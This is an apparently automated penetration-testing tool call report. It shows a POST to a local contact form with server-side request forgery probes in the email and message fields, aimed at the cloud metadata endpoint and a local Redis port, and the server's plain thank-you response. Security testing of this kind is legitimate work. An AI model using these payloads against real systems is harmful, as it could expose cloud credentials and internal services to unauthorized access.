# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-8
- **Identifier**: contact_ssti_url_email_ssrf
- **Call ID**: 3JX3PigblnzetMsxWHITUEsZe10

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: name=test&email=http://169.254.169.254/latest/meta-data/&message=http://127.0.0.1:6379
redirect-times: 0
show-request: "no"
timeout: 15
url: http://127.0.0.1:32780/contact.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32780/contact.php)
[info] request packet (358 bytes):
POST /contact.php HTTP/1.1
Host: 127.0.0.1:32780
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 106

name=test&email=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F&message=http%3A%2F%2F127.0.0.1%3A6379
[info] remote 127.0.0.1:32780 is open
[info] dns: 221ns, connect: 176.932µs, server: 918.123µs, total: 1.541832ms
[info] response: HTTP/1.1 200 OK (body size: 782)
[info] response packet [size:959] saved to /home/djx/yakit-projects/temp/http-response-1279448945.txt
[info] response packet (959 bytes):
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Fri, 04 Dec 2026 04:52:43 GMT
Content-Type: text/html; charset=UTF-8
Connection: keep-alive
X-Powered-By: PHP/7.4.33
Content-Length: 770

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Contact</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <div class="sidebar">
        <div class="logo">
            <img src="images/logo.png" width="120" height="100">
        </div>
        <ul>
            <li><a href="/home.php">Home</a></li>
            <li><a href="/about.php">About</a></li>
            <li><a href="/contact.php">Contact</a></li>
            <li><a href="/login.php">Login</a></li>
        </ul>
    </div>
    <div class="content">
        <h1>Contact Us</h1>
        <p>Thanks for contacting us, we will be in touch with you shortly.</p>    </div>
</body>
</html>


``````````

## STDERR

(empty)
